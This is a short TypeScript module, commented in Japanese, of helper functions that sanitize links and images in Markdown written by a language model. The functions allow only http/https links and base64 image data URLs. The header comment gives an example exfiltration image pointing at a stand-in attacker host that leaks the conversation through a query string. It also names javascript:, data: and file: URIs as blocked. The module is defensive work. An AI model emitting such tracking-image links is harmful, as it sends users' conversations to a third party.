/**
 * LLM 出力 Markdown の多層防御ヘルパー
 * - 外部 URL への直接 WebView ナビゲーションを遮断（http/https のみ安全リンク扱い、javascript:/data:/file: 等を拒否）
 * - 外部トラッキング画像 (![x](https://attacker/leak?q=...)) による会話流出を React レベルでも遮断
 */

const SAFE_IMAGE_DATA_URL_RE =
  /^data:image\/(?:png|jpeg|webp|gif);base64,[A-Za-z0-9+/=\s]+$/i;

export function sanitizeMarkdownLinkHref(rawHref: string | undefined): string | null {
  if (!rawHref) return null;
  const trimmed = rawHref.trim();
  if (/^https?:\/\//i.test(trimmed)) {
    return trimmed;
  }
  return null;
}

export function isAllowedMarkdownImageSrc(rawSrc: string | undefined): boolean {
  if (!rawSrc) return false;
  return SAFE_IMAGE_DATA_URL_RE.test(rawSrc.trim());
}
